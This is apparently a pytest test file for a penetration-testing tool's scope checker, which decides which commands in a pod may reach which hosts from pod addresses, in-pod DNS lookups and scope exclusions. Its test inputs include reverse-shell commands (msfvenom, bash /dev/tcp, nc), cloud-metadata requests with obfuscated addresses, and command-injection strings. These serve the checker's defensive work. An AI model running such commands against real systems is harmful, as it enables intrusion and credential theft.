"""The scope check against the pod: the pod's own addresses, its DNS lookups (unread, late, replaced and empty
answers), derived names and the exclusions a resolved address meets."""
import logging
import subprocess
import threading
from types import SimpleNamespace
from typing import Any, cast

import pytest
from fixtures.engyaml import engagement_model
from fixtures.fake_docker import no_client
from fixtures.gate_rig import SI
from fixtures.pod import FakePod, scripted_exec
from fixtures.profiles import sides
from fixtures.scope import scope_check
from fixtures.scope_rig import ScopeRig
from fixtures.scope_verdicts import CFG
from fixtures.scope_verdicts import blocked as _blocked
from fixtures.scope_verdicts import reason as _reason
from fixtures.scope_verdicts import refusal as _refusal

from magi.engagement.models import ScopeEntry
from magi.exec.extract.tables import Reader
from magi.exec.scope import ScopeCheck, Verdict
from magi.exec.service import RESOLVE_SCRIPT, parse_resolved


def _host_resolver_unused(h: str) -> tuple[set[str], str]:
    raise AssertionError(f"resolved {h} outside the pod")


IP_ADDR = """1: lo    inet 127.0.0.1/8 scope host lo\\       valid_lft forever preferred_lft forever
1: lo    inet6 ::1/128 scope host \\       valid_lft forever preferred_lft forever
42: eth0    inet 172.17.0.2/16 brd 172.17.255.255 scope global eth0\\       valid_lft forever preferred_lft forever
42: eth0    inet6 fe80::42:acff:fe11:2/64 scope link \\       valid_lft forever preferred_lft forever
7: tun0    inet 10.10.15.246/23 scope global tun0\\       valid_lft forever preferred_lft forever
8: tun1    inet 10.8.0.2 peer 10.8.0.1/32 scope global tun1\\       valid_lft forever preferred_lft forever
__MAGI_GW__
default via 172.17.0.1 dev eth0
"""


def test_pod_self_addresses_are_parsed_without_gateways_peers_or_loopback():
    from magi.exec.service import parse_self_addresses
    assert parse_self_addresses(IP_ADDR) == {"172.17.0.2", "10.10.15.246", "10.8.0.2"}
    # without iproute2: `hostname -I`; a default gateway is never self even when listed as an address
    assert parse_self_addresses("10.10.15.246 172.17.0.1 0.0.0.0 \n__MAGI_GW__\ndefault via 172.17.0.1 dev eth0\n") == {"10.10.15.246"}
    assert parse_self_addresses("") == set()


def test_exec_service_pod_probes_pass_names_as_arguments():
    """A looked-up name reaches `getent` as an argument, never shell text; one not DNS-shaped is not asked.
    A pod that cannot be asked, or whose script fails, answers no own address and for no name it would ask."""
    from magi.exec.service import SELF_PROBE, ExecError, ExecService
    calls: list[list[str]] = []

    class Svc(ExecService):
        def _raw(self, cmd, *, stdin=None, user=None):
            calls.append(list(cmd))
            if cmd[2] == SELF_PROBE:
                return 0, IP_ADDR, ""
            return 0, ("portal.box.htb 10.129.5.5      STREAM portal.box.htb\nportal.box.htb 10.129.5.5      DGRAM\n"
                       "www.acme.example 203.0.113.10    STREAM edge-7.cdn.example\n"), ""

    svc = Svc("exegol-x", client=no_client())
    assert svc.self_addresses() == {"172.17.0.2", "10.10.15.246", "10.8.0.2"}
    got = svc.resolve_many(["www.acme.example", "portal.box.htb", "x;id", "-oProxyCommand=id", "$(id)", "nx.invalid"])
    assert calls[-1] == ["sh", "-c", RESOLVE_SCRIPT, "sh", "nx.invalid", "portal.box.htb", "www.acme.example"]
    assert got == {"portal.box.htb": ({"10.129.5.5"}, ""), "www.acme.example": ({"203.0.113.10"}, "edge-7.cdn.example"),
                   "nx.invalid": (set(), ""), "x;id": (set(), ""), "-oProxyCommand=id": (set(), ""), "$(id)": (set(), "")}

    class Down(ExecService):
        failure: object = ExecError("pod container exegol-x not found")

        def _raw(self, cmd, *, stdin=None, user=None):
            if isinstance(self.failure, Exception):
                raise self.failure
            return 137, "a.example 203.0.113.10 STREAM a.example\n", ""

    down = Down("exegol-x", client=no_client())
    for down.failure in (ExecError("pod container exegol-x not found"), ConnectionRefusedError("docker.sock"), None):
        assert down.resolve_many(["a.example", "x;id"]) == {"x;id": (set(), "")}, down.failure
    down.failure = ExecError("pod container exegol-x not found")
    assert down.self_addresses() == set()
    down.failure = RuntimeError("no pod failure")
    for probe in (down.self_addresses, lambda: down.resolve_many(["a.example"])):
        with pytest.raises(RuntimeError):
            probe()


def test_the_pods_routes_are_each_private_or_public_network_and_its_link_and_a_pod_that_cannot_be_asked_has_no_answer():
    """As iproute2 prints them: a route through a gateway, the VPN's own, one address and an IPv6 network.
    The default and one that leads nowhere name none."""
    from magi.exec.service import ROUTES_PROBE, ExecError
    printed = ("default via 172.17.0.1 dev eth0 \nunreachable 10.9.0.0/16 \n10.10.10.5 dev tun0 scope link metric 5 \n"
               "10.10.14.0/23 dev tun0 proto kernel scope link src 10.10.14.7 \n10.129.0.0/16 via 10.10.14.1 dev tun0 \n"
               "dead:beef:2::/64 dev tun0 proto kernel metric 256 pref medium\n")
    pod = scripted_exec(lambda script: (0, printed, "") if script == ROUTES_PROBE else (1, "", ""))
    assert {str(r.net): r.dev for r in pod.routes() or ()} == dict.fromkeys(
        ("10.10.10.5/32", "10.10.14.0/23", "10.129.0.0/16", "dead:beef:2::/64"), "tun0")

    def down(script):
        raise ExecError("pod container exegol-x not found")
    assert scripted_exec(down).routes() is None


def test_a_lookup_cut_short_is_no_answer_and_a_name_that_does_not_exist_is_one(tmp_path):
    """The script's `getent` answers one name, knows no second and hangs on a third, which is left out, whatever it
    had printed."""
    path = f"{tmp_path}:/usr/bin:/bin"
    for name, body in (("getent", ('case $2 in up.lab) echo "10.0.0.7 STREAM up.lab";; '
                                   'slow.lab) echo "10.0.0.8 STREAM slow.lab"; exec sleep 9;; *) exit 2;; esac')),
                       ("timeout", 'shift; exec /usr/bin/timeout 0.5 "$@"')):
        (tmp_path / name).write_text(f"#!/bin/sh\n{body}\n")
        (tmp_path / name).chmod(0o755)
    names = ["no.lab", "slow.lab", "up.lab"]
    out = subprocess.run(["sh", "-c", RESOLVE_SCRIPT, "sh", *names], env={"PATH": path}, capture_output=True, text=True,
                         check=True).stdout
    assert parse_resolved(out, names) == {"no.lab": (set(), ""), "up.lab": ({"10.0.0.7"}, "")}


def test_a_reply_of_dockers_that_is_out_of_shape_is_a_pod_that_could_not_be_asked():
    """The `ExecError` says which field is missing or mistyped and nothing the reply held.
    An error that is no reply of Docker's reaches the caller as it is."""
    from fixtures.fake_docker import Client

    from magi.exec.service import ExecError, ExecService

    class Pod:
        """A container modelling docker's exec API (`fixtures.fake_docker.ByName`): `start` is raised or is the
        exec's output (an attached exec's socket ends at once), `inspect` its inspect."""
        id = "c1"

        def __init__(self) -> None:
            self.start: Any = output
            self.inspect: Any = done

        def exec_create(self, container, cmd, **kw):
            return {"Id": "e1"}

        def exec_start(self, exec_id, **kw):
            if kw.get("socket"):
                return SimpleNamespace(sendall=lambda data: None, shutdown=lambda how: None, recv=lambda n: b"",
                                       close=lambda: None, settimeout=lambda timeout: None)
            if isinstance(self.start, Exception):
                raise self.start
            return self.start

        def exec_inspect(self, exec_id):
            return self.inspect

    output, done = (b"a.example 203.0.113.10 STREAM a.example\n", b""), {"ExitCode": 0}
    pod = Pod()
    svc = ExecService("exegol-x", client=cast(Any, Client({"exegol-x": pod})))
    assert svc.resolve_many(["a.example"]) == {"a.example": ({"203.0.113.10"}, "")}
    held = {"Running": False, "ProcessConfig": {"arguments": ["-p", "hunter2-in-the-reply"]}}
    for pod.start, pod.inspect, said in ((output, held, "holds no ExitCode"), (output, None, "NoneType, not an object"),
                                         (output, {"ExitCode": "0", **held}, "ExitCode of type str"),
                                         (output, {"ExitCode": True}, "ExitCode of type bool"),
                                         (ValueError("hunter2-in-the-reply is not a valid stream"), done, "frame")):
        assert svc.resolve_many(["a.example"]) == {} and svc.self_addresses() == set(), said
        for stdin in (None, b"x") if pod.start is output else (None,):
            with pytest.raises(ExecError, match="malformed reply from Docker") as e:
                svc.sh("cat", stdin=stdin)
            assert said in str(e.value) and "hunter2" not in str(e.value), str(e.value)
    pod.start, pod.inspect = output, done

    def unshaped(get, api=None) -> ExecService:
        return ExecService("exegol-x", client=cast(Any, Client(get, api=api)))

    def no_object(name):
        raise Exception("Can't create Container from hunter2-in-the-reply")       # noqa: TRY002 - as docker-py does

    create = SimpleNamespace(exec_create=lambda name, cmd, **kw: {"Warnings": ["hunter2-in-the-reply"]})
    for bad, said in ((unshaped(no_object), "a container inspect answered no object"),
                      (unshaped({"exegol-x": pod}, create), "an exec create holds no Id")):
        assert bad.resolve_many(["a.example"]) == {} and bad.self_addresses() == set(), said
        with pytest.raises(ExecError, match="malformed reply from Docker") as e:
            bad.sh("true")
        assert said in str(e.value) and "hunter2" not in str(e.value), str(e.value)
    pod.start = TypeError("no reply of Docker's")
    for probe in (lambda: svc.resolve_many(["a.example"]), svc.self_addresses, lambda: svc.sh("true")):
        with pytest.raises(TypeError):
            probe()


def test_a_pod_read_that_fails_is_logged_once_with_the_pod_and_the_cause(caplog):
    """One warning on the exec service's logger names the pod and the exception or exit status."""
    from magi.exec.service import ExecError, ExecService

    class Pod(ExecService):
        answer: object = (0, "", "")

        def _raw(self, cmd: list[str] | str, *, stdin: bytes | None = None,
                 user: str | None = None) -> tuple[int, str, str]:
            if isinstance(self.answer, Exception):
                raise self.answer
            return cast(tuple[int, str, str], self.answer)

    pod = Pod("exegol-x", client=no_client())
    caplog.set_level(logging.WARNING, logger="magi.exec.service")

    def logged() -> list[str]:
        lines = [r.getMessage() for r in caplog.records if r.name == "magi.exec.service"]
        caplog.clear()
        return lines

    pod.resolve_many(["a.example"])
    pod.self_addresses()
    assert logged() == []
    pod.answer = ExecError("pod container exegol-x not found")
    pod.resolve_many(["a.example", "b.example"])
    [line] = logged()
    assert "exegol-x" in line and "2 name(s)" in line and "ExecError: pod container exegol-x not found" in line
    pod.self_addresses()
    [line] = logged()
    assert "exegol-x" in line and "own addresses" in line and "ExecError: pod container exegol-x not found" in line
    pod.answer = (137, "", "killed")
    pod.resolve_many(["a.example"])
    [line] = logged()
    assert "exegol-x" in line and "ExecError: name lookup exited 137: killed" in line


def test_pod_own_address_is_an_implicit_destination_and_nothing_else_is():
    """The pod's tun address passes as LHOST/listener/callback; another private address (the VPN peer, a neighbour,
    the docker gateway) is still refused; scope.out and an operator deny still win over 'self'."""
    from magi.exec.service import parse_self_addresses
    rules: list[dict] = []
    sc = scope_check("host 10.129.5.5", rules={"scope_rules": rules})
    pod = FakePod(own=parse_self_addresses(IP_ADDR))
    sc.bind_pod(pod)
    sc.resolver = _host_resolver_unused
    for ok in ("msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.15.246 LPORT=4444 -f elf -o s.elf",
               "nc -lvnp 4444 -s 10.10.15.246", "bash -c 'bash -i >& /dev/tcp/10.10.15.246/4444 0>&1'",
               "curl 'http://10.129.5.5/ping?host=10.10.15.246'", "python3 -m http.server 8000 --bind 10.10.15.246"):
        assert sc.verdict(ok) is None, ok
    for cmd, host in (("nc 10.10.15.247 4444", "10.10.15.247"),                      # a neighbour on the VPN
                      ("msfvenom -p x LHOST=10.10.14.9 LPORT=4444", "10.10.14.9"),
                      ("nmap -p- 172.17.0.1", "172.17.0.1"),                         # the docker gateway
                      ("curl http://10.8.0.1/", "10.8.0.1"),                         # the VPN peer
                      ("nmap 10.10.14.0/23", "10.10.14.0/23")):                      # self is one address, not its net
        v = sc.verdict(cmd)
        assert v is not None and v.host == host and not v.explicit, cmd
    assert sc.destination_verdict("10.10.15.246") is None                           # gui_rdp/gui_vnc to itself
    rules.append({"host": "10.10.15.246", "action": "deny"})
    assert _blocked(sc, "nc 10.10.15.246 4444") == ("10.10.15.246", True)
    out = scope_check("host 10.129.5.5", out=["host 10.10.15.246"])
    out.bind_pod(FakePod(own={"10.10.15.246"}))
    assert _blocked(out, "nc 10.10.15.246 4444") == ("10.10.15.246", True)
    unbound = scope_check("host 10.129.5.5")
    assert unbound.verdict("nc 10.10.15.246 4444") is not None                      # no pod, no self


def test_a_link_local_address_is_covered_by_scope_in_or_an_operator_allow_alone():
    """Such an address is a link neighbour or the metadata service; the pod's own is refused too, zone aside.
    Tooling, incidental and login-only hosts cover none, and no scope.in name resolving to one derives it."""
    rules: list[dict] = []
    lab = engagement_model(scope={"in": [{"kind": "host", "value": "portal.box.htb"}],
                                  "login_only": ["169.254.10.20", "198.51.100.20"]},
                           pod={"extra_allow": ["169.254.169.254", "fe80::/10", "0.0.0.0/0"]})
    cfg = {**CFG["pods"], "incidental_hosts": [*CFG["pods"]["incidental_hosts"], "169.254.0.0/16"]}
    sc = ScopeCheck.from_engagement(lab, *sides("lab"), cfg, rules={"scope_rules": rules})
    assert sc is not None
    sc.bind_pod(FakePod(own={"fe80::42:acff:fe11:2", "169.254.3.3", "172.17.0.2"},
                         dns={"portal.box.htb": ({"169.254.169.254", "fe80::1"}, "")}))
    refused = (("curl http://169.254.169.254/latest/meta-data/", "169.254.169.254"),
               ("curl http://2852039166/", "169.254.169.254"), ("curl http://[::ffff:a9fe:a9fe]/", "169.254.169.254"),
               ("curl --resolve portal.box.htb:80:2852039166 http://portal.box.htb/", "169.254.169.254"),
               ("ssh admin@169.254.10.20", "169.254.10.20"), ("ping6 -c1 fe80::1%eth0", "fe80::1"),
               ("nc fe80::42:acff:fe11:3 4444", "fe80::42:acff:fe11:3"), ("nmap -sn 169.254.0.0/16", "169.254.0.0/16"),
               ("nmap -sn 169.254.0.0/15", "169.254.0.0/15"),
               ("nc fe80::42:acff:fe11:2%eth0 4444", "fe80::42:acff:fe11:2"),                  # the pod's own
               ("ping6 -c1 fe80::42:acff:fe11:2%tun0", "fe80::42:acff:fe11:2"),                # or a neighbour's
               ("python3 -m http.server 8000 --bind 169.254.3.3", "169.254.3.3"))
    for cmd, host in refused:
        v = sc.verdict(cmd)
        assert v is not None and (v.host, v.explicit, v.link_local) == (host, False, True), cmd
    for ok in ("ssh admin@198.51.100.20", "curl http://203.0.113.9/", "curl http://portal.box.htb/",
               "nc -lvnp 4444 -s 172.17.0.2"):
        assert sc.verdict(ok) is None, ok
    unknown = sc.verdict("nmap -p 80 192.0.2.7 169.254.169.254", reader=Reader.SCRIPT)
    assert unknown is not None and [(u.host, u.link_local) for u in unknown.undeclared] == [("169.254.169.254", True)]

    rules.append({"host": "169.254.0.0/16", "action": "allow"})
    for cmd, host in refused:                                          # 169.254.0.0/15 is not inside the allowed network
        inside = host.startswith("169.254.") and host != "169.254.0.0/15"
        assert _refusal(sc.verdict(cmd)) == (None if inside else (host, False)), cmd
    zoned = scope_check("host fe80::1%eth0", "cidr 169.254.169.0/24")
    for ok in ("ping6 -c1 fe80::1%eth0", "curl http://[fe80::1]/", "curl http://169.254.169.254/latest/meta-data/"):
        assert zoned.verdict(ok) is None, ok
    assert _blocked(scope_check("host 10.0.0.1", out=["host fe80::1%eth0"]), "ping6 fe80::1") == ("fe80::1", True)
    named = scope_check("host 10.0.0.1", "host 0251.0376.012.024")       # a numeric name is no declaration of its address
    named.bind_pod(FakePod(dns={"0251.0376.012.024": ({"169.254.10.20"}, "")}))
    for cmd in ("curl http://169.254.10.20/", "curl http://0251.0376.012.024/"):
        v = named.verdict(cmd)
        assert v is not None and (v.host, v.link_local) == ("169.254.10.20", True), cmd


def test_a_dotted_quad_behind_the_colons_of_a_host_field_is_read_and_its_exclusion_refuses_it():
    """A dotted quad counts wherever it stands, behind the colons of an empty `host:port:` field included: curl's
    `connect-to` naming a scope.out address is refused in a config file's content and on a command line."""
    sc = scope_check("host 10.0.0.1", out=["host 192.0.2.9"])
    assert _refusal(sc.verdict('connect-to = "::192.0.2.9:80"\n')) == ("192.0.2.9", True)
    assert _blocked(sc, "curl --connect-to ::192.0.2.9:80 http://10.0.0.1/") == ("192.0.2.9", True)
    assert sc.verdict("curl --connect-to ::10.0.0.1:80 http://10.0.0.1/") is None


def test_pod_self_addresses_are_cached_and_refreshed():
    """Read once per ScopeCheck; a miss re-reads after `self_retry` (a VPN reconnect changes the tun address), and
    `refresh` forgets the cache."""
    sc = scope_check("host 10.129.5.5")
    pod = FakePod(own={"10.10.15.246"})
    sc.bind_pod(pod)
    sc.resolver = _host_resolver_unused
    assert sc.verdict("nc 10.10.15.246 4444") is None and sc.verdict("nc 10.10.15.246 4445") is None
    assert pod.calls.count("self") == 1
    pod.own = {"10.10.14.30"}                                                     # reconnected: a new tun address
    assert sc.verdict("nc 10.10.14.30 4444") is not None                             # inside self_retry: cached
    sc.self_retry = 0.0
    assert sc.verdict("nc 10.10.14.30 4444") is None
    assert sc.verdict("nc 10.10.15.246 4444") is not None                            # the old address is gone
    calls = pod.calls.count("self")
    sc.refresh()
    assert sc.verdict("nc 10.10.14.30 4444") is None and pod.calls.count("self") == calls + 1


def test_an_unread_lookup_is_refused_as_unread_and_asked_again_once_resolve_retry_has_passed(monkeypatch):
    """Unread is an explicit refusal where scope.out holds a network; an address only that name derives
    is undeclared."""
    clock = SimpleNamespace(now=5000.0, monotonic=lambda: clock.now)
    monkeypatch.setattr("magi.exec.scope.time", clock)
    sc = scope_check("host portal.box.htb", out=["cidr 198.51.100.0/24"])
    pod = FakePod(dns={"portal.box.htb": ({"203.0.113.10"}, "")})
    pod.silent = True
    sc.bind_pod(pod)
    by_name, by_address = "curl http://portal.box.htb/", "nmap -p 443 203.0.113.10"

    def asked() -> int:
        return sum(c != "self" for c in pod.calls)

    v = sc.verdict(by_name)
    assert v is not None and v.unread and _refusal(v) == ("portal.box.htb", True) and asked() == 1
    assert "portal.box.htb" in v.reason and "scope.out" in v.reason
    assert _refusal(sc.verdict(by_address)) == ("203.0.113.10", False)
    pod.silent = False
    clock.now = 5014.999
    v = sc.verdict(by_name)
    assert v is not None and v.unread and asked() == 1                   # inside resolve_retry: not asked again
    clock.now = 5015.0
    assert sc.verdict(by_name) is None and sc.verdict(by_address) is None and asked() == 2
    pod.dns["portal.box.htb"] = ({"198.51.100.7"}, "")
    sc.refresh()
    v = sc.verdict(by_name)
    assert v is not None and not v.unread and v.reason.startswith("portal.box.htb resolves to 198.51.100.7")


@pytest.mark.parametrize("one_instant", [False, True])
def test_a_lookup_answered_late_replaces_no_newer_unread_one(monkeypatch, one_instant):
    """`one_instant`: the clock reads the same for both lookups, and the one asked later is still the later."""
    if one_instant:
        monkeypatch.setattr("magi.exec.scope.time", SimpleNamespace(monotonic=lambda: 5000.0))
    asking, answer = threading.Event(), threading.Event()

    class Pod(FakePod):
        def resolve_many(self, names):
            late = not any(c != "self" for c in self.calls)
            found = super().resolve_many(names)
            if not late:
                return {}
            asking.set()
            assert answer.wait(10)
            return found

    sc = scope_check("host portal.box.htb", out=["cidr 198.51.100.0/24"])
    pod = Pod(dns={"portal.box.htb": ({"203.0.113.10"}, "")})
    sc.bind_pod(pod)
    line = "curl http://portal.box.htb/"
    first: list[Verdict | None] = []
    early = threading.Thread(target=lambda: first.append(sc.verdict(line)))
    early.start()
    assert asking.wait(10)
    v = sc.verdict(line)
    assert v is not None and v.unread
    answer.set()
    early.join(10)
    assert len(first) == 1 and first[0] is not None and first[0].unread      # the newer, unread lookup decides it
    v = sc.verdict(line)
    assert v is not None and v.unread and sum(c != "self" for c in pod.calls) == 2


def test_a_kept_lookup_another_call_replaced_while_this_one_waited_on_the_pod_decides_it(monkeypatch):
    """A call waiting on the pod for a second name does not pass on the first answer it read before it waited."""
    clock = SimpleNamespace(now=0.0, monotonic=lambda: clock.now)
    monkeypatch.setattr("magi.exec.scope.time", clock)
    asking, answer = threading.Event(), threading.Event()

    class Pod(FakePod):
        def resolve_many(self, names):
            found = super().resolve_many(names)
            if "b.box.htb" in names:
                asking.set()
                assert answer.wait(10)
            return found

    rules = {"scope_rules": [{"host": h, "action": "allow"} for h in ("a.box.htb", "b.box.htb")]}
    sc = scope_check("host 10.0.0.1", out=["cidr 198.51.100.0/24"], rules=rules)
    pod = Pod(dns={"a.box.htb": ({"203.0.113.10"}, ""), "b.box.htb": ({"203.0.113.11"}, "")})
    sc.bind_pod(pod)
    assert sc.verdict("curl http://a.box.htb/") is None                       # kept `resolve_ttl`
    clock.now = sc.resolve_ttl - 1.0
    waited: list[Verdict | None] = []
    both = threading.Thread(target=lambda: waited.append(sc.verdict("curl http://a.box.htb/ http://b.box.htb/")))
    both.start()
    assert asking.wait(10)
    clock.now = sc.resolve_ttl + 1.0
    pod.dns["a.box.htb"] = ({"198.51.100.7"}, "")
    assert _refusal(sc.verdict("curl http://a.box.htb/")) == ("a.box.htb", True)
    answer.set()
    both.join(10)
    assert len(waited) == 1 and _refusal(waited[0]) == ("a.box.htb", True)
    assert waited[0] is not None and waited[0].reason.startswith("a.box.htb resolves to 198.51.100.7")


def test_a_held_targets_lookup_another_call_found_unread_decides_a_call_waiting_on_its_second_lookup(monkeypatch):
    """The name decided is a scope.in host's canonical name; the held target's own lookup is what turns unread."""
    clock = SimpleNamespace(now=0.0, monotonic=lambda: clock.now)
    monkeypatch.setattr("magi.exec.scope.time", clock)
    asking, answer = threading.Event(), threading.Event()

    class Pod(FakePod):
        def resolve_many(self, names):
            found = super().resolve_many(names)
            if "edge.cdn.htb" in names:
                asking.set()
                assert answer.wait(10)
            return found

    held = ScopeEntry(kind="host", value="shop.box.htb")
    sc = ScopeCheck([ScopeEntry(kind="host", value="www.box.htb"), held], [], (), (), None, held=[held])
    pod = Pod(dns={"www.box.htb": ({"203.0.113.10"}, "edge.cdn.htb"), "shop.box.htb": ({"203.0.113.7"}, ""),
                      "edge.cdn.htb": ({"203.0.113.10"}, "")})
    sc.bind_pod(pod)
    assert sc.verdict("curl http://www.box.htb/") is None                     # both scope.in names kept `resolve_ttl`
    clock.now = sc.resolve_ttl - 1.0
    waited: list[Verdict | None] = []
    canonical = threading.Thread(target=lambda: waited.append(sc.verdict("curl http://edge.cdn.htb/")))
    canonical.start()
    assert asking.wait(10)
    clock.now = sc.resolve_ttl + 1.0
    pod.unanswered = frozenset({"shop.box.htb"})
    v = sc.verdict("curl http://www.box.htb/")
    assert v is not None and v.unread
    answer.set()
    canonical.join(10)
    assert len(waited) == 1 and waited[0] is not None and waited[0].unread and waited[0].host == "edge.cdn.htb"
    assert "the pod could not be asked what shop.box.htb resolves to" in waited[0].reason


def test_an_empty_answer_is_kept_resolve_retry_and_any_other_resolve_ttl_by_the_clock(monkeypatch):
    """A canonical name alone is no empty answer; `refresh` forgets both kinds."""
    clock = SimpleNamespace(now=5000.0, monotonic=lambda: clock.now)
    monkeypatch.setattr("magi.exec.scope.time", clock)
    sc = ScopeCheck.from_entries([ScopeEntry(kind="host", value="portal.box.htb")])
    pod = FakePod()
    sc.bind_pod(pod)
    by_address, canonical = "nmap -p 443 203.0.113.10", "edge-7.cdnhost.net"

    def asked() -> int:
        return sum("portal.box.htb" in c for c in pod.calls if c != "self")

    assert sc.verdict(by_address) is not None and asked() == 1
    pod.dns["portal.box.htb"] = ({"203.0.113.10"}, "")
    clock.now = 5000.0 + sc.resolve_retry - 0.001
    assert sc.verdict(by_address) is not None and asked() == 1      # inside resolve_retry: the empty answer stands
    clock.now = asked_again = 5000.0 + sc.resolve_retry
    assert sc.verdict(by_address) is None and asked() == 2          # at resolve_retry: asked again, the address derived
    pod.dns.clear()
    clock.now = asked_again + sc.resolve_ttl - 0.001
    assert sc.verdict(by_address) is None and asked() == 2          # an address: inside resolve_ttl
    clock.now = asked_again + sc.resolve_ttl
    assert sc.verdict(by_address) is not None and asked() == 3      # at resolve_ttl: asked again, nothing behind it

    pod.dns["portal.box.htb"] = (set(), canonical)
    sc.refresh()
    assert sc.destination_verdict(canonical) is None and asked() == 4          # refresh forgot the empty answer
    pod.dns.clear()
    clock.now += sc.resolve_ttl - 0.001
    assert sc.destination_verdict(canonical) is None and asked() == 4          # a canonical name alone: inside resolve_ttl
    clock.now += 0.001
    assert sc.destination_verdict(canonical) is not None and asked() == 5


@pytest.mark.parametrize("out, looked", [([], 0), ([{"kind": "host", "value": "old.app.test"}], 0),
                                         ([{"kind": "cidr", "value": "10.9.0.0/24"}], 1)])
def test_a_line_looks_its_names_up_in_one_call_and_only_where_an_exclusion_can_hold_an_address(
        tmp_path, monkeypatch, out, looked):
    """The pod is asked once where `scope.out` can hold what a name resolves to, and not at all where it holds nothing
    or a name; the line runs either way."""
    names = [f"n{i}.app.test" for i in range(4)]
    rig = ScopeRig(tmp_path, monkeypatch, scope={"in": [{"kind": "host", "value": SI}, {"kind": "domain", "value": "*.app.test"}],
                                                 "out": out})
    call = rig.session()
    rig.net.calls.clear()
    assert rig.runs(call, "curl -s " + " ".join(f"http://{n}/" for n in names))
    asked = [c for c in rig.net.calls if c != "self"]
    assert len(asked) == looked and all(set(names) <= set(c) for c in asked), asked
    rig.close()


def test_derived_names_resolve_in_the_pod_and_never_into_private_ranges():
    """In-scope names resolve through the pod (its VPN/lab DNS), all in one call; a routable result and the CNAME
    target are derived, a private/CGNAT/ULA/loopback/docker-gateway result is not unless scope.in names it."""
    dns = {"portal.box.htb": ({"203.0.113.10", "172.17.0.1", "10.129.9.9", "100.64.1.1", "fd00::1", "::ffff:172.18.0.1",
                               "169.254.169.254"}, "edge-7.cdn.example"),
           "api.box.htb": ({"198.51.100.7"}, "")}
    sc = ScopeCheck.from_entries([ScopeEntry(kind="host", value="portal.box.htb"),
                                  ScopeEntry(kind="host", value="api.box.htb"),
                                  ScopeEntry(kind="host", value="10.129.5.5")])
    pod = FakePod(dns=dns)
    sc.bind_pod(pod)
    assert sc.verdict("nmap -p 443 203.0.113.10") is None
    assert sc.verdict("curl -sk https://198.51.100.7/") is None
    assert sc.verdict("curl https://edge-7.cdn.example/ -H 'Host: portal.box.htb'") is None
    assert [c for c in pod.calls if c != "self"] == [("api.box.htb", "portal.box.htb")]    # one batched lookup, cached
    for cmd, host in (("nmap 172.17.0.1", "172.17.0.1"), ("curl http://10.129.9.9/", "10.129.9.9"),
                      ("curl http://100.64.1.1/", "100.64.1.1"), ("curl http://[fd00::1]/", "fd00::1"),
                      ("curl http://[::ffff:172.18.0.1]/", "172.18.0.1"),
                      ("curl http://169.254.169.254/", "169.254.169.254")):
        v = sc.verdict(cmd)
        assert (v.host if v else None) == host, cmd                    # none of them is derived
    declared = ScopeCheck.from_entries([ScopeEntry(kind="host", value="portal.box.htb"),
                                        ScopeEntry(kind="cidr", value="10.129.0.0/16")])
    declared.bind_pod(FakePod(dns=dns))
    assert declared.verdict("curl http://10.129.9.9/") is None          # otherwise in scope
    assert declared.verdict("nmap 172.17.0.1") is not None


def test_a_login_only_or_tooling_name_is_reached_and_what_it_resolves_to_is_not():
    """Derivation looks up scope.in names alone.
    Such a name that resolves into scope.out is still refused."""
    e = engagement_model("client", "c", pod={"extra_allow": ["mirror.tools.test", "*.vps.test"]}, scope={
        "in": [{"kind": "host", "value": "app.acme.test"}], "out": [{"kind": "host", "value": "203.0.113.66"}],
        "login_only": ["sso.idp.test", "*.login.test"]})
    dns = {"app.acme.test": ({"198.51.100.10"}, "app.cdn.test"), "sso.idp.test": ({"203.0.113.50"}, "idp.cdn.test"),
           "eu.login.test": ({"203.0.113.51"}, ""), "mirror.tools.test": ({"203.0.113.60"}, "mirror.cdn.test"),
           "c2.vps.test": ({"203.0.113.70"}, ""), "abc.oast.fun": ({"203.0.113.80"}, ""),
           "old.vps.test": ({"203.0.113.66"}, "")}
    sc = ScopeCheck.from_engagement(e, *sides("client"), CFG["pods"])
    assert sc is not None
    pod = FakePod(dns=dns)
    sc.bind_pod(pod)
    assert _blocked(sc, "curl http://203.0.113.50/") == ("203.0.113.50", False)
    assert [c for c in pod.calls if c != "self"] == [("app.acme.test",)]            # derivation: the scope.in name
    for cmd in ("curl -s https://sso.idp.test/login", "curl https://eu.login.test/authorize",
                "curl http://mirror.tools.test/pkg.tgz", "nc c2.vps.test 443", "curl http://abc.oast.fun/x"):
        assert sc.verdict(cmd) is None, cmd
    for cmd, host in (("nmap -sV 203.0.113.50", "203.0.113.50"), ("curl https://idp.cdn.test/", "idp.cdn.test"),
                      ("curl https://eu.login.test/ && curl http://203.0.113.51/", "203.0.113.51"),
                      ("curl http://203.0.113.60/", "203.0.113.60"), ("curl http://mirror.cdn.test/", "mirror.cdn.test"),
                      ("nc c2.vps.test 443 && nc 203.0.113.70 443", "203.0.113.70"),
                      ("curl http://abc.oast.fun/ && curl http://203.0.113.80/", "203.0.113.80")):
        assert _blocked(sc, cmd) == (host, False), cmd
    assert sc.classify("203.0.113.50") == "unknown"
    assert _reason(sc, "curl http://old.vps.test/") == (
        "old.vps.test resolves to 203.0.113.66: 203.0.113.66 is explicitly out of scope")
    for cmd in ("curl http://198.51.100.10/", "curl https://app.cdn.test/"):
        assert sc.verdict(cmd) is None, cmd
    lab = ScopeCheck.from_engagement(engagement_model("lab", "l", scope={"in": [{"kind": "host", "value": "10.10.11.5"}]}),
                                     *sides("lab"), CFG["pods"])
    assert lab is not None
    lab.bind_pod(FakePod(dns={"deb.debian.org": ({"203.0.113.90"}, "debian.map.cdn.test")}))
    assert lab.verdict("curl https://deb.debian.org/debian/") is None                # the lab's package mirror
    for cmd, host in (("nmap -sV 203.0.113.90", "203.0.113.90"),
                      ("curl http://debian.map.cdn.test/", "debian.map.cdn.test")):
        assert _blocked(lab, cmd) == (host, False), cmd
